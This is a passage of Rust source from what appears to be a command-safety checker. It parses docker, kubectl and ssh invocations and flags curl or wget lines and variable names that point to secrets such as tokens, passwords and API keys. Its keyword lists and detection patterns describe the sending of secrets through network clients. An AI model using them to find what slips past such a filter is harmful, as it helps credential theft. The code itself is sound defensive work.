        [] => true,
        before @ [first, .., last] | before @ [first @ last] => {
            (!last.starts_with(b"-") || last == b"--")
                && !is_one_of(last, "exec run")
                && !is_one_of(basename(first), OTHERS)
                && super::runs_its_words(before)
                && !names_a_place(before)
        }
    };
    places.take(MOST_PLACES).find(is_run)
}

// Whether the word behind these is the container, the image or the host that a
// command runs in: `docker run -e A=b mail`, `ssh -p 22 mail`.
fn names_a_place(before: &[Vec<u8>]) -> bool {
    const CONTAINERS: &str = "docker podman nerdctl docker-compose podman-compose";
    const FLAGS: &str = "--rm --init --privileged --interactive --tty --detach --no-tty --no-TTY \
        --no-deps --service-ports --use-aliases --build --read-only --quiet --quiet-pull \
        --quiet-build --remove-orphans --publish-all --no-healthcheck --oom-kill-disable \
        --sig-proxy --disable-content-trust --latest --replace --no-hosts --rmi --tls-verify \
        --stdin --attach --command --leave-stdin-open --expose --wait --insecure-skip-tls-verify";
    let program = basename(&before[0]);
    let of_kubectl = is_one_of(program, "kubectl oc");
    // The options of one letter that take a value.
    let (letters, subcommands): (&[u8], _) = match program {
        b"ssh" => (b"BbcDEeFIiJLlmOopQRSWw", ""),
        b"gcloud" | b"vagrant" => (b"c", "ssh"),
        _ if of_kubectl => (b"cfklnosv", "exec run rsh"),
        _ if is_one_of(program, CONTAINERS) => (b"acefhlmnpuvw", "exec run"),
        _ => return false,
    };
    let is_subcommand = |w: &Vec<u8>| is_one_of(w, subcommands);
    let from = match subcommands {
        "" => Some(0),
        _ => before[1..].iter().position(is_subcommand).map(|at| at + 1),
    };
    let Some(from) = from else {
        return false;
    };
    let mut rest = before[from + 1..].iter();
    while let Some(word) = rest.next() {
        let takes_next = match &word[..] {
            b"--" => return false,
            [b'-', b'-', ..] => !word.contains(&b'=') && !is_one_of(word, FLAGS),
            // `-it`, `-itv VOLUME`, `-p80:80`
            [b'-', short @ ..] => {
                short.iter().position(|b| letters.contains(b)) == Some(short.len().wrapping_sub(1))
            }
            _ => return false,
        };
        if takes_next {
            rest.next();
        }
    }
    true
}

fn is_client(word: &Word) -> bool {
    literal(word).is_some_and(|word| is_one_of(basename(word), "curl wget"))
}

// Where a text names curl or wget.
fn client_in(text: &[u8]) -> Option<usize> {
    let find = |name: &str| memchr::memmem::find(text, name.as_bytes());
    [find("curl"), find("wget")].into_iter().flatten().min()
}

// Whether a line names curl or wget and behind it a secret, which `is_named`
// tells of the words behind the text.
fn has_client_line(text: &[u8], is_named: bool) -> bool {
    let mut lines = text.split(|b| *b == b'\n');
    lines.any(|line| client_in(line).is_some_and(|at| is_named || has_secret_word(&line[at..])))
}

// Whether the shell may make the name of this program of a word.
fn may_be(program: &[u8], word: &Word, text: &[u8]) -> bool {
    match &word.value {
        Fact::Known(values) => values.iter().any(|v| meets(basename(&v.bytes), program)),
        // The name of the variable tells it: `"$TEE"`.
        _ => holds(&text[word.span.clone()].to_ascii_lowercase(), program),
    }
}

fn names_a_server(text: &[u8]) -> bool {
    holds(text, b"http://") || holds(text, b"https://")
}

fn redirects(nodes: &[Node]) -> impl Iterator<Item = &Redirect> {
    nodes.iter().filter_map(|n| match &n.kind {
        Kind::Redirect(redirect) => Some(redirect),
        _ => None,
    })
}

/// Whether the name of a variable ends in a word for a secret, or in one with
/// only qualifiers after it: `GITHUB_TOKEN`, `api_key_old`, but not `TOKEN_FILE`.
///
/// It is not `secret_filter::is_secret_name`, which is made for output. There the
/// value is judged too, and here the name alone blocks a command.
pub fn names_secret(name: &[u8]) -> bool {
    const SECRETS: &str = "password passwd passphrase dbpass db_pass secret secretkey secret_key \
        token sessionkey session_key apikey api_key accesskey access_key privatekey private_key \
        signingkey signing_key encryptionkey encryption_key credential bearer webhook _pat _pwd";
    const QUALIFIERS: &str = "id ids value val hash b64 base64 hex enc encrypted encoded raw str \
        string pem cert json prod production dev development staging stage test local old new \
        current primary secondary backup main default";
    if name.is_empty() || !name.iter().all(|b| is_name_byte(*b)) {
        return false;
    }
    let lower = name.to_ascii_lowercase();
    let mut head = &lower[..];
    loop {
        if SECRETS
            .split(' ')
            .any(|word| head.ends_with(word.as_bytes()))
        {
            return true;
        }
        let Some(at) = head.iter().rposition(|b| *b == b'_') else {
            return false;
        };
        let last = &head[at + 1..];
        let is_number = !last.is_empty() && last.iter().all(u8::is_ascii_digit);
        if !is_number && !is_one_of(last, QUALIFIERS) {
            return false;
        }
        head = &head[..at];
    }
}

fn has_secret_word(name: &[u8]) -> bool {
    [
        "TOKEN",
        "SECRET",
        "PASSWORD",
        "APIKEY",
        "API_KEY",
        "ACCESSKEY",
        "ACCESS_KEY",
    ]
    .iter()
    .any(|word| holds(name, word.as_bytes()))
}
